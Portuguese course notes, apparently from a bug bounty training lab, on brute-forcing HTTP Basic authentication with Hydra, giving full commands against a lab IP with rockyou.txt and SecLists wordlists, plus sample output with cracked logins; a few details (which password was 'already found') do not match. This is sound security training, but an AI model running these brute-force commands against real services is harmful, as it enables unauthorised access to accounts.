---
tipo: curso
notion_id: 1c3b843c69aa810088c6c41d3b0ada45
fonte_url: https://app.notion.com/p/1c3b843c69aa810088c6c41d3b0ada45
titulo_original: Username Brute Force
caminho_original:
- GDS Defence
- Conteúdo
- Cursos
- Cursos
- Bug Bounty Course
- Bug Bounty Hunter Courses Notes
- Login Brute Forcing
- Login Brute Notes
tags_originais:
- Basic HTTP Auth Brute Forcing
ultima_edicao_origem: '2025-03-27T17:41:19.110Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/curso
- origem/gds-defence
- tema/protocolos-de-rede
- estudo/aula
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Bug Bounty Course/Bug Bounty Hunter Courses Notes/Login Brute Forcing/Login Brute Notes/Username Brute Force 1c3b843c69aa810088c6c41d3b0ada45.md
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
papel_estudo: aula
curso: Bug Bounty Course
modulo: Login Brute Forcing
---
# Username Brute Force

[[14 - Red Team e avaliação de segurança/Cursos/Bug Bounty Course/00 - Curso - Bug Bounty Course#Login Brute Forcing|Bug Bounty Course]]

Tags: Basic HTTP Auth Brute Forcing
Página: 4

### Ataques de Força Bruta com Hydra e Listas de Palavras Separadas

Agora que conhecemos o uso básico do Hydra, vamos tentar outro exemplo de ataque a autenticação HTTP básica usando listas de palavras separadas para nomes de usuário e senhas.

### Listas de Palavras

Uma das listas de senhas mais usadas é o **rockyou.txt**, que possui mais de 14 milhões de senhas únicas, classificadas pela frequência com que aparecem, coletadas de bancos de dados vazados online. A menos que uma senha seja realmente única, essa lista provavelmente a conterá. O `rockyou.txt` já está disponível no Pwnbox. Se estivermos usando o Hydra em uma VM local, poderíamos baixar essa lista do Repositório GitHub do Hashcat. A lista pode ser encontrada no seguinte diretório:

```
Gabriel D@htb[/htb]$ locate rockyou.txt

/opt/useful/SecLists/Passwords/Leaked-Databases/rockyou.txt
```

Para a lista de nomes de usuários, utilizaremos a seguinte lista do SecLists:

```
Gabriel D@htb[/htb]$ locate names.txt

/opt/useful/SecLists/Usernames/Names/names.txt
```

Esta é uma lista curta de nomes de usuários comuns que podem ser encontrados em qualquer servidor.

### Ataque Nome de Usuário/Senha

O Hydra requer pelo menos 3 flags específicas se as credenciais estiverem em uma única lista para realizar um ataque de força bruta contra um serviço web:

1. **Credenciais**
2. **Host de Destino**
3. **Caminho de Destino**

As credenciais também podem ser separadas por nomes de usuário e senhas. Podemos usar a flag `-L` para a lista de nomes de usuário e a flag `-P` para a lista de senhas. Como não queremos forçar todos os nomes de usuários em combinação com as senhas nas listas, podemos dizer ao Hydra para parar após o primeiro login bem-sucedido especificando a flag `-f`.

**Dica:** Adicionaremos a flag `-u` para que ele tente todos os usuários em cada senha, em vez de tentar todas as 14 milhões de senhas em um usuário, antes de passar para o próximo.

```
Gabriel D@htb[/htb]$ hydra -L /opt/useful/SecLists/Usernames/Names/names.txt -P /opt/useful/SecLists/Passwords/Leaked-Databases/rockyou.txt -u -f 178.35.49.134 -s 32901 http-get /
```

**Saída esperada:**

```
[DATA] max 16 tasks per 1 server, overall 16 tasks, 243854766 login tries (l:17/p:14344398), ~15240923 tries per task
[DATA] attacking http-get://178.35.49.134:32901/
[STATUS] 9105.00 tries/min, 9105 tries in 00:01h, 243845661 to do in 446:22h, 16 active

<...SNIP...>
[32901][http-get] host: 178.35.49.134   login: thomas   password: thomas1

[STATUS] attack finished for SERVER_IP (valid pair found)
1 of 1 target successfully completed, 1 valid password found
```

Observamos que ainda podemos encontrar o mesmo par de credenciais funcionando, mas neste caso, levou muito mais tempo para encontrá-los, cerca de 30 minutos. Isso ocorre porque, embora senhas padrão sejam frequentemente usadas juntas, elas claramente não estão entre as principais em listas individuais. Portanto, seja o nome de usuário ou a senha está enterrado profundamente em nossa lista, levando muito mais tempo para ser encontrado.

### Força Bruta com Nomes de Usuário ou Senhas

Se quisermos forçar apenas o nome de usuário ou a senha, podemos atribuir um nome de usuário ou senha estático com a mesma flag, mas em minúsculas. Por exemplo, podemos forçar senhas para o usuário de teste adicionando `-l test`, e então adicionando uma lista de senhas com `-P rockyou.txt`.

Como já encontramos a senha na seção anterior, podemos atribuí-la estaticamente com a flag `-p` e apenas forçar nomes de usuários que possam usar essa senha.

```
Gabriel D@htb[/htb]$ hydra -L /opt/useful/SecLists/Usernames/Names/names.txt -p amormio -u -f 178.35.49.134 -s 32901 http-get /
```

**Saída esperada:**

```
Hydra (https://github.com/vanhauser-thc/thc-hydra)
[DATA] max 16 tasks per 1 server, overall 16 tasks, 17 login tries (l:17/p:1), ~2 tries per task
[DATA] attacking http-get://178.35.49.134:32901/

[32901][http-get] host: 178.35.49.134   login: abbas   password: amormio
1 of 1 target successfully completed, 1 valid password found
```

O Hydra ([https://github.com/vanhauser-thc/thc-hydra](https://github.com/vanhauser-thc/thc-hydra)) mostra que encontramos a senha correta mais rapidamente quando sabemos a senha e apenas forçamos os nomes de usuários.
